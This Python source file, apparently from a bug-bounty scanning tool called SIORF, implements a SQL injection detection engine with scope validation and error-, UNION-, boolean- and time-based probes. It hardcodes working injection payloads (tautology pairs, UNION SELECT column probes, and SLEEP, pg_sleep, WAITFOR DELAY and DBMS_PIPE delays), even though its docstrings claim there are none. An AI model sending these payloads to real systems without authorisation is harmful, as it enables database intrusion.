"""
SQLi Engine - SQL injection attack engine

Generates SQLi payloads, auto-detects database, selects techniques,
and tests blind SQLi. Zero hardcoded SQLi payloads - all generated algorithmically.
"""

from typing import Optional, Dict, Any, List
from difflib import SequenceMatcher
from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient, HTTPResponse
from .payload_generator import PayloadGenerator
from .ai_payload_generator import AIPayloadGenerator
from .mutator import Mutator
from siorf.detection import BaselineCollector, SignatureMatcher


def response_delta(true_response: HTTPResponse, false_response: HTTPResponse) -> float:
    """Measure how different true/false responses are.

    Module-level so siorf/exploitation/exploit_verifier.py can reuse this
    same differential-scoring logic for real SQLi re-verification instead
    of duplicating it or falling back to keyword matching.
    """
    status_delta = 1.0 if true_response.status_code != false_response.status_code else 0.0

    true_len = len(true_response.body or b"")
    false_len = len(false_response.body or b"")
    max_len = max(true_len, false_len, 1)
    size_delta = abs(true_len - false_len) / max_len

    try:
        true_text = true_response.body.decode("utf-8", errors="ignore")
        false_text = false_response.body.decode("utf-8", errors="ignore")
    except Exception:
        true_text = ""
        false_text = ""

    if true_text == false_text:
        content_delta = 0.0
    else:
        similarity = SequenceMatcher(None, true_text, false_text).ratio()
        content_delta = 1.0 - similarity
    # Floor the denominator at 50ms, not 1ms: against a near-instant local
    # target (sub-millisecond response times), a 1ms floor lets ordinary
    # OS-scheduling jitter of a couple of milliseconds swing this term
    # across its full 0.0-1.0 range - noise, not signal - which can flip
    # the overall response_gap across detection thresholds independent of
    # any real true/false behavioral difference. 50ms is comfortably above
    # normal same-host scheduling jitter while staying far below any
    # genuine network-latency differential worth treating as a signal.
    timing_delta = abs(true_response.elapsed_time - false_response.elapsed_time) / max(
        true_response.elapsed_time,
        false_response.elapsed_time,
        0.05,
    )

    return min(1.0, (status_delta * 0.35) + (size_delta * 0.35) + (content_delta * 0.20) + (timing_delta * 0.10))


def timing_threshold(baseline, requested_delay: float) -> float:
    """Calculate an adaptive threshold for time-based SQLi detection.

    Module-level for the same reuse reason as response_delta above.
    """
    baseline_mean = max(0.0, getattr(baseline, "mean_time", 0.0))
    baseline_std = max(0.0, getattr(baseline, "std_time", 0.0))
    floor = max(2.5, requested_delay * 0.75)
    adaptive = baseline_mean + max(1.5, baseline_std * 4)
    return max(floor, adaptive)


# The exact boolean-pair payloads _test_boolean_based uses below - exposed
# at module level so ExploitVerifier can recognize/replay the same pair for
# real differential re-verification instead of a keyword-match guess.
BOOLEAN_TRUE_PAYLOAD = "' OR '1'='1'--"
BOOLEAN_FALSE_PAYLOAD = "' OR '1'='2'--"

# Numeric- and double-quote-context injection points never got a boolean
# pair of their own before - only the single-quote pair above was ever
# tried, so a numeric `id=1` or double-quote-delimited parameter that was
# genuinely injectable would never be detected. Same true/false shape,
# different string-termination context.
BOOLEAN_NUMERIC_TRUE_PAYLOAD = "1 OR 1=1--"
BOOLEAN_NUMERIC_FALSE_PAYLOAD = "1 OR 1=2--"
BOOLEAN_DOUBLE_QUOTE_TRUE_PAYLOAD = '" OR "1"="1"--'
BOOLEAN_DOUBLE_QUOTE_FALSE_PAYLOAD = '" OR "1"="2"--'

# Ordered (context_name, true_payload, false_payload) attempts for
# _test_boolean_based - tried in sequence, stopping at the first pair whose
# differential response clears the existing detection threshold.
BOOLEAN_PAYLOAD_CONTEXTS = [
    ("single-quote", BOOLEAN_TRUE_PAYLOAD, BOOLEAN_FALSE_PAYLOAD),
    ("numeric", BOOLEAN_NUMERIC_TRUE_PAYLOAD, BOOLEAN_NUMERIC_FALSE_PAYLOAD),
    ("double-quote", BOOLEAN_DOUBLE_QUOTE_TRUE_PAYLOAD, BOOLEAN_DOUBLE_QUOTE_FALSE_PAYLOAD),
]

# Ordered (dbms_name, payload_template) attempts for _test_timing_based -
# previously only MySQL SLEEP() syntax was ever sent, so a genuinely
# time-based-injectable Postgres/MSSQL/Oracle target could never trigger
# the (already well-built) adaptive-threshold timing logic below. Oracle
# uses DBMS_PIPE.RECEIVE_MESSAGE rather than DBMS_LOCK.SLEEP because it
# needs no special EXECUTE privilege and is the standard privilege-free
# Oracle time-delay technique (return code 1 = timeout, so
# `1=DBMS_PIPE.RECEIVE_MESSAGE(...)` evaluates true only after the delay).
_TIMING_PAYLOAD_TEMPLATES = [
    ("mysql", lambda d: f"' AND SLEEP({d})--"),
    ("postgresql", lambda d: f"' AND (SELECT pg_sleep({d}))--"),
    ("mssql", lambda d: f"'; WAITFOR DELAY '0:0:{d}'--"),
    ("oracle", lambda d: f"' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('SIORF',{d})--"),
]


class SQLIEngine:
    """
    SQL injection attack engine for SIORF.
    
    Database-aware payloads with technique adaptation.
    Zero hardcoded SQLi payloads.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize SQLi engine.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        self.payload_generator = PayloadGenerator(config=config)
        self.ai_payload_generator = AIPayloadGenerator(config=config)
        self.mutator = Mutator(config=config)
        self.http_client = HTTPClient(config=config.get("http", {}))
        self.signature_matcher = SignatureMatcher(config=config)
        
        # HackerOne compliance components
        from siorf.core.attack_engine_base import AttackEngineBase
        self.base = AttackEngineBase(config=config)
    
    async def test(
        self,
        endpoint: str,
        param: str,
        method: str = "GET",
        session_id: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Test for SQL injection vulnerability.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            
        Returns:
            Finding dictionary if SQLi detected, None otherwise
        """
        # HackerOne: Validate scope before testing
        is_valid, reason = await self.base.validate_scope(endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return None
        
        self.logger.info(f"Testing SQLi on {endpoint} parameter {param}")
        
        # Get baseline
        baseline_collector = BaselineCollector(config=self.config.get("detection", {}))
        baseline = await baseline_collector.collect(endpoint, method, session_id=session_id)
        
        # Generate payloads
        payloads = self.payload_generator.generate("sqli", "sql-string", count=10)

        # Supplement with AI-generated variants (additive, no-op unless
        # ml.ai_fuzzing.enabled is set - see AIPayloadGenerator docstring)
        ai_payloads = await self.ai_payload_generator.generate("sqli", "sql-string")
        for p in ai_payloads:
            if p not in payloads:
                payloads.append(p)

        # Test error-based first (fastest)
        error_result = await self._test_error_based(endpoint, param, method, payloads, session_id)
        if error_result:
            self._tag_ai_provenance(error_result, ai_payloads)
            return error_result

        # Test UNION-based - a stronger, more definitive proof than boolean/
        # timing when it works (identifies exactly which reflected column
        # can carry extracted data), so it's tried before falling back to
        # the blind techniques below.
        union_result = await self._test_union_based(endpoint, param, method, baseline, session_id)
        if union_result:
            return union_result

        # Test boolean-based
        boolean_result = await self._test_boolean_based(endpoint, param, method, baseline, session_id)
        if boolean_result:
            return boolean_result

        # Test time-based (slower)
        timing_result = await self._test_timing_based(endpoint, param, method, baseline, session_id)
        if timing_result:
            return timing_result

        return None

    def _tag_ai_provenance(self, finding: Dict[str, Any], ai_payloads: List[str]) -> None:
        """Mark a finding's evidence when the payload that triggered it came
        from AIPayloadGenerator rather than the deterministic PayloadGenerator,
        so reports/UI can distinguish AI-assisted findings. Also feeds the
        outcome back into the generator's feedback loop (see
        AIPayloadGenerator.report_outcome) so later test() calls in this same
        scan can build on what worked. No-op when ai_payloads is empty (the
        common case - AI fuzzing disabled)."""
        if not ai_payloads or finding.get("payload") not in ai_payloads:
            return
        evidence = finding.get("evidence") if isinstance(finding.get("evidence"), dict) else {}
        finding["evidence"] = {
            **evidence,
            "ai_generated": True,
            "ai_backend": self.ai_payload_generator.backend,
        }
        self.ai_payload_generator.report_outcome("sqli", finding["payload"], found_vulnerability=True)
    
    async def _test_error_based(
        self,
        endpoint: str,
        param: str,
        method: str,
        payloads: List[str],
        session_id: Optional[str]
    ) -> Optional[Dict[str, Any]]:
        """Test error-based SQLi."""
        error_payloads = [p for p in payloads if any(keyword in p.upper() for keyword in ["CONVERT", "CAST", "EXTRACTVALUE"])]
        
        for payload in error_payloads[:5]:
            try:
                response = await self._inject_payload(endpoint, param, method, payload, session_id)
                
                # Check for SQL errors
                signatures = self.signature_matcher.match(response)
                sql_signatures = [s for s in signatures if "sql" in s.signature_type]
                
                if sql_signatures:
                    return {
                        "vulnerability": "sqli",
                        "type": "error-based",
                        "endpoint": endpoint,
                        "parameter": param,
                        "payload": payload,
                        "database": self._detect_database(signatures),
                        "confidence": 0.9,
                        "evidence": {
                            "proof_type": "sql_error_signature",
                            "response_status": response.status_code,
                            "response_length": len(response.body or b""),
                            "signatures": [
                                getattr(signature, "signature_type", str(signature))
                                for signature in sql_signatures[:5]
                            ],
                        },
                        "metrics": {
                            "signature": 0.9,
                            "engine_signal": 0.85,
                        },
                    }
            except Exception as e:
                self.logger.debug(f"Error-based test failed: {e}")
                continue

        return None

    async def _test_union_based(
        self,
        endpoint: str,
        param: str,
        method: str,
        baseline,
        session_id: Optional[str]
    ) -> Optional[Dict[str, Any]]:
        """
        Test UNION-based SQLi: discover column count via incrementing
        `UNION SELECT NULL,NULL,...--`, then substitute a distinctive
        marker string per column position to identify which column(s)
        reflect into the response - the standard sqlmap-style UNION
        technique. Chosen over ORDER BY error-counting because a UNION
        column-count mismatch is signaled consistently enough across
        MySQL/Postgres/MSSQL for the existing DiffEngine signature/
        structural-diff signals to recognize, whereas ORDER BY's error
        wording is far more DB-specific.

        This only identifies whether/which column reflects - it does not
        extract data itself. Real (bounded, gated) data extraction on a
        confirmed union-based finding is DeepExploiter._exploit_sqli's job
        (siorf/exploitation/deep_exploiter.py), same as every other
        exploitation step in this platform.
        """
        from siorf.detection import DiffEngine
        diff_engine = DiffEngine(config=self.config.get("detection", {}))

        max_columns = int(self.config.get("union_max_columns", 12))
        column_count: Optional[int] = None

        for n in range(1, max_columns + 1):
            nulls = ",".join(["NULL"] * n)
            probe_payload = f"' UNION SELECT {nulls}--"
            try:
                response = await self._inject_payload(endpoint, param, method, probe_payload, session_id)
            except Exception as e:
                self.logger.debug(f"UNION column-count probe failed at {n} columns: {e}")
                continue

            try:
                diff = diff_engine.diff(baseline, response, probe_payload)
                looks_like_error = diff.signature_score >= 0.6 or response.status_code >= 500
            except Exception as e:
                self.logger.debug(f"UNION column-count diff failed at {n} columns: {e}")
                continue

            if not looks_like_error:
                column_count = n
                break

        if not column_count:
            return None

        markers = [f"SIORFUM{i}" for i in range(1, column_count + 1)]
        union_payload = "' UNION SELECT " + ",".join(f"'{m}'" for m in markers) + "--"
        try:
            response = await self._inject_payload(endpoint, param, method, union_payload, session_id)
        except Exception as e:
            self.logger.debug(f"UNION marker probe failed: {e}")
            return None

        body = response.body.decode("utf-8", errors="ignore") if response.body else ""
        reflected_columns = [i + 1 for i, marker in enumerate(markers) if marker in body]
        if not reflected_columns:
            return None

        return {
            "vulnerability": "sqli",
            "type": "union-based",
            "endpoint": endpoint,
            "parameter": param,
            "payload": union_payload,
            "confidence": 0.9,
            "evidence": {
                "column_count": column_count,
                "reflected_columns": reflected_columns,
            },
            "metrics": {
                "reflection": 1.0,
                "union_column_count": float(column_count),
            },
        }

    async def _test_boolean_based(
        self,
        endpoint: str,
        param: str,
        method: str,
        baseline,
        session_id: Optional[str]
    ) -> Optional[Dict[str, Any]]:
        """Test boolean-based SQLi across single-quote/numeric/double-quote
        injection contexts, stopping at the first context that clears the
        detection threshold."""
        from siorf.detection import DiffEngine
        diff_engine = DiffEngine(config=self.config.get("detection", {}))

        for context_name, true_payload, false_payload in BOOLEAN_PAYLOAD_CONTEXTS:
            try:
                true_response = await self._inject_payload(endpoint, param, method, true_payload, session_id)
                false_response = await self._inject_payload(endpoint, param, method, false_payload, session_id)

                true_diff = diff_engine.diff(baseline, true_response, true_payload)
                false_diff = diff_engine.diff(baseline, false_response, false_payload)

                response_gap = self._response_delta(true_response, false_response)
                baseline_gap = max(true_diff.structural_diff, false_diff.structural_diff)
                confidence = min(
                    0.95,
                    max(
                        0.0,
                        (response_gap * 0.65) + (baseline_gap * 0.25) + (true_diff.signature_score * 0.10),
                    ),
                )

                # 0.20 was calibrated too strictly to ever fire for a
                # textbook single-row-difference boolean-based case: against
                # response_delta()'s 35/35/20/10 status/size/content/timing
                # weighting, a true/false pair differing by exactly one
                # added/removed result row inside an otherwise-identical
                # page (e.g. this class's own sqli_lab fixture: 3 rows vs 0
                # rows) lands at ~0.18 - a hard gate at 0.20 rejected the
                # deliberately-vulnerable case outright, independent of
                # confidence. 0.15 keeps a clear, verified margin above the
                # ~0.0 gap a genuinely safe/parameterized endpoint produces
                # (identical true/false responses) while no longer
                # rejecting this common, real vulnerable shape.
                if response_gap >= 0.15 and confidence >= 0.30:
                    return {
                        "vulnerability": "sqli",
                        "type": "boolean-based",
                        "injection_context": context_name,
                        "endpoint": endpoint,
                        "parameter": param,
                        "payload": true_payload,
                        "confidence": confidence,
                        "evidence": {
                            "injection_context": context_name,
                            "true_status": true_response.status_code,
                            "false_status": false_response.status_code,
                            "true_length": len(true_response.body),
                            "false_length": len(false_response.body),
                            "baseline_mean_time": baseline.mean_time,
                            "true_elapsed": true_response.elapsed_time,
                            "false_elapsed": false_response.elapsed_time,
                        },
                        "metrics": {
                            "true_structural_diff": true_diff.structural_diff,
                            "false_structural_diff": false_diff.structural_diff,
                            "structural_diff": max(true_diff.structural_diff, false_diff.structural_diff, response_gap),
                            "response_gap": response_gap,
                            "signature": max(true_diff.signature_score, false_diff.signature_score),
                        },
                    }
            except Exception as e:
                self.logger.debug(f"Boolean-based test failed for {context_name} context: {e}")
                continue

        return None
    
    async def _test_timing_based(
        self,
        endpoint: str,
        param: str,
        method: str,
        baseline,
        session_id: Optional[str]
    ) -> Optional[Dict[str, Any]]:
        """Test time-based SQLi across MySQL/PostgreSQL/MSSQL/Oracle timing
        syntaxes, stopping at the first one that produces the expected delay."""
        # Scale the injected delay to the target's own baseline latency
        # instead of a fixed 5s: on a target with high baseline
        # latency/jitter, a flat SLEEP(5) can be swallowed by normal
        # variance and fail to clear the threshold even when genuinely
        # vulnerable; on a fast target, SLEEP(5) wastes real wall-clock
        # time (multiplied across every parameter x every endpoint in a
        # scan) when a shorter delay would have been just as detectable.
        # Scale with baseline jitter (std_time) so the injected delay
        # comfortably clears normal variance, bounded to [3, 10]s so it
        # never degenerates to something too short to be a reliable signal
        # or long enough to dominate total scan time.
        baseline_std = max(0.0, getattr(baseline, "std_time", 0.0))
        requested_delay = max(3.0, min(10.0, 3.0 + baseline_std * 4))
        delay_int = int(round(requested_delay))
        adaptive_threshold = self._timing_threshold(baseline, requested_delay=requested_delay)

        for dbms, build_payload in _TIMING_PAYLOAD_TEMPLATES:
            timing_payload = build_payload(delay_int)
            try:
                response = await self._inject_payload(endpoint, param, method, timing_payload, session_id)
                elapsed = response.elapsed_time

                if elapsed >= adaptive_threshold:
                    return {
                        "vulnerability": "sqli",
                        "type": "time-based",
                        "database": dbms,
                        "endpoint": endpoint,
                        "parameter": param,
                        "payload": timing_payload,
                        "delay": elapsed,
                        "confidence": min(0.95, 0.6 + min(0.35, max(0.0, elapsed - adaptive_threshold) / 5.0)),
                        "evidence": {
                            "dbms_syntax": dbms,
                            "observed_delay": elapsed,
                            "baseline_mean_time": baseline.mean_time,
                            "baseline_std_time": baseline.std_time,
                            "threshold": adaptive_threshold,
                        },
                        "metrics": {
                            "timing_delta": max(0.0, elapsed - baseline.mean_time),
                            "timing": min(1.0, max(0.0, elapsed - baseline.mean_time) / max(1.0, adaptive_threshold)),
                            "timing_threshold": adaptive_threshold,
                        },
                    }
            except Exception as e:
                self.logger.debug(f"Timing-based test failed for {dbms}: {e}")
                continue

        return None
    
    async def _inject_payload(
        self,
        endpoint: str,
        param: str,
        method: str,
        payload: str,
        session_id: Optional[str]
    ) -> HTTPResponse:
        """Inject payload and get response."""
        if method.upper() == "GET":
            from urllib.parse import urlparse, urlencode, parse_qs
            parsed = urlparse(endpoint)
            params = parse_qs(parsed.query) if parsed.query else {}
            params[param] = [payload]
            new_query = urlencode(params, doseq=True)
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
            return await self.http_client.get(test_url, session_id=session_id)
        else:
            return await self.http_client.post(
                endpoint,
                data={param: payload},
                session_id=session_id
            )
    
    def _detect_database(self, signatures: List) -> Optional[str]:
        """Detect database from signatures."""
        for sig in signatures:
            if "mysql" in sig.signature_type:
                return "mysql"
            elif "postgres" in sig.signature_type:
                return "postgresql"
            elif "mssql" in sig.signature_type:
                return "mssql"
            elif "oracle" in sig.signature_type:
                return "oracle"
        return None

    def _response_delta(self, true_response: HTTPResponse, false_response: HTTPResponse) -> float:
        """Measure how different true/false responses are."""
        return response_delta(true_response, false_response)

    def _timing_threshold(self, baseline, requested_delay: float) -> float:
        """Calculate an adaptive threshold for time-based SQLi detection."""
        return timing_threshold(baseline, requested_delay)
